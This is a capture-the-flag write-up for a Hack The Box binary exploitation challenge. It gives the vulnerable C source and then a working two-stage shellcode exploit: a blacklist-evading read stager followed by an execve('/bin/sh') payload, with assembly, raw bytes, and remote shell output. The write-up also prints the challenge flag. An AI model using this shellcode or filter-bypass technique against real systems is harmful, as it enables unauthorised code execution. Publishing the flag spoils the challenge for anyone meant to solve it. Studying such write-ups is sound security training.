# Execute :  WRITEUP.md
## Technical Deep-Dive

### Challenge Details
- **Name:** Execute
- **Difficulty:** Easy (4.8★)
- **XP:** 260
- **Category:** Binary Exploitation (pwn)
- **Flag:** `HTB{627a1c37099baa54ef3b750fab38910b}`

### Source Code (`execute.c`)
```c
// gcc execute.c -z execstack -o execute
#include <signal.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>

void setup() {
    setvbuf(stdin,  NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    alarm(0x7f);
}

int check(char *a, char *b, int size, int op) {
    for(int i = 0; i < op; i++) {
        for(int j = 0; j < size-1; j++) {
            if(a[i] == b[j])
                return 0;
        }
    }
    return 1337;
}

int main(){
    char buf[62];
    char blacklist[] = "\x3b\x54\x62\x69\x6e\x73\x68\xf6\xd2\xc0\x5f\xc9\x66\x6c\x61\x67";
    setup();
    puts("Hey, just because I am hungry doesn't mean I'll execute everything");
    int size = read(0, buf, 60);
    if(!check(blacklist, buf, size, strlen(blacklist))) {
        puts("Hehe, told you... won't accept everything");
        exit(1337);
    }
    ( ( void (*) () ) buf) ();
}
```

### Vulnerability Analysis

**1. Executable stack.** Compiled with `-z execstack`, the stack page carries the `executable` permission. `main` ends with `((void(*)())buf)()` :  an indirect call into our input buffer.

**2. The blacklist (`check`).** For each byte `a[i]` in the 16-byte blacklist and each input byte `b[j]`, if they match → return 0 → `exit(1337)`. Otherwise return 1337 (pass). So **any single forbidden byte anywhere in the input fails it.** Disassembled blacklist:
```
3b 54 62 69 6e 73 68 f6 d2 c0 5f c9 66 6c 61 67
 ;  T  b  i  n  s  h  f6 d2 c0  _  c9  f  l  a  g
```
This blocks `/bin/sh` (needs `b i n s h`), the word `flag` (needs `f l a g`), `_`, `;`, `T`, plus high bytes `f6 d2 c0 c9`. It also effectively blocks emitting `0x3b` (the `execve` syscall number) as an immediate byte, and blocks the common `xor reg,reg` encodings that need `0xc0`.

**3. The critical weakness :  check scope.** The blacklist only inspects the result of the **first** `read(0, buf, 60)`. It is never re-run on any subsequent input. Because the stack is executable and the process is a normal Linux process, our shellcode can invoke `read(0, ...)` itself to receive a **second payload directly from the socket**. That second payload is never passed through `check()`, so it may contain any bytes :  including `/bin/sh` and `execve` (`0x3b`).

### Exploit: Two-Stage Stager

**Stage 1 (34 bytes, blacklist-clean).** It does not run the shell :  it re-reads from stdin into the executable stack and jumps there:
```asm
mov  eax, 0              ; syscall number 0 = read
mov  edi, 0              ; fd 0 = stdin
lea  rsi, [rsp+0x80]     ; destination: above current stack frame (RWX)
mov  edx, 0x1000         ; count
syscall                  ; read(0, rsp+0x80, 0x1000)
add  rsp, 0x80           ; rsp -> buffer holding stage 2
jmp  rsp                 ; execute stage 2
```
Bytes (`nasm`-verified):
```
b800000000 bf00000000 488db42480000000 ba00100000 0f05 4881c480000000 ffe4
```
None of these bytes appear in the blacklist, so `check()` passes.

> **Encoding gotcha:** the correct `lea rsi,[rsp+0x80]` is `48 8d b4 24 80 00 00 00`. A naive `48 8d 74 24 80` encodes disp8 `0x80` = **−128**, i.e. `rsp−0x80`, and the trailing `00 00 00` become stray instructions :  it crashes. Likewise `add rsp,0x80` must be imm32 `48 81 c4 80 00 00 00`; `48 83 c4 80` uses imm8 `0x80` = **−128** and moves rsp the wrong way. Always assemble with `nasm` and diff the bytes.

**Stage 2 (27 bytes, unrestricted).** Classic `execve("/bin/sh", NULL, NULL)`:
```asm
xor  eax, eax
mov  rbx, 0xff978cd091969dd1   ; negated form of "/bin/sh\0"
neg  rbx                       ; rbx = "/bin/sh\0"
push rbx
push rsp
pop  rdi                       ; rdi -> "/bin/sh"
cdq                            ; rdx = 0
push rdx
push rdi
push rsp
pop  rsi                       ; rsi = argv
mov  al, 0x3b                  ; execve
syscall
```
Bytes:
```
31c0 48bbd19d9691d08c97ff 48f7db 53 54 5f 99 52 57 54 5e b03b 0f05
```

**Interaction sequence:**
1. Send **Stage 1 only** (34 B). `main`'s `read(0, buf, 60)` returns 34; `check()` passes (clean bytes); `call rdx` runs Stage 1.
2. Stage 1 calls `read(0, rsp+0x80, 0x1000)` and **blocks** waiting for more input on stdin (the socket).
3. Send **Stage 2** (27 B). It is consumed by Stage 1's `read()`, never by `check()`.
4. Stage 1 `jmp rsp` → Stage 2 → `execve("/bin/sh")` → interactive shell.

> **Do not** concatenate Stage 1 + Stage 2 into one write: `main`'s `read` would take up to 60 bytes and swallow Stage 2, whose bytes are blacklisted → rejection.

### Result
```
$ python3 solve.py 154.57.164.75 30983 "id; cat flag.txt"
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
HTB{627a1c37099baa54ef3b750fab38910b}
```
Flag read from `/home/ctf/flag.txt` as user `ctf` (uid 1000).

### Why the naive one-stage approach fails
A single-stage `execve("/bin/sh")` shellcode is impossible to fit cleanly: the letters `b i n s h` and `f l a g` are forbidden, and `0x3b` (execve) can't be emitted as an immediate without arithmetic tricks that are fragile and tight within 60 bytes. Splitting into an unchecked second stage via the program's own `read()` sidesteps the entire denylist.

### Files
- `execute.c` :  challenge source
- `execute` :  provided ELF64 PIE binary (execstack, not stripped)
- `solve.py` :  working remote solver (two-stage stager)
- `RUNBOOK.md` :  operational guide
- `EXECUTIVE_REPORT.md` :  management summary
- `POC.md` :  proof of concept with the full exploit and output
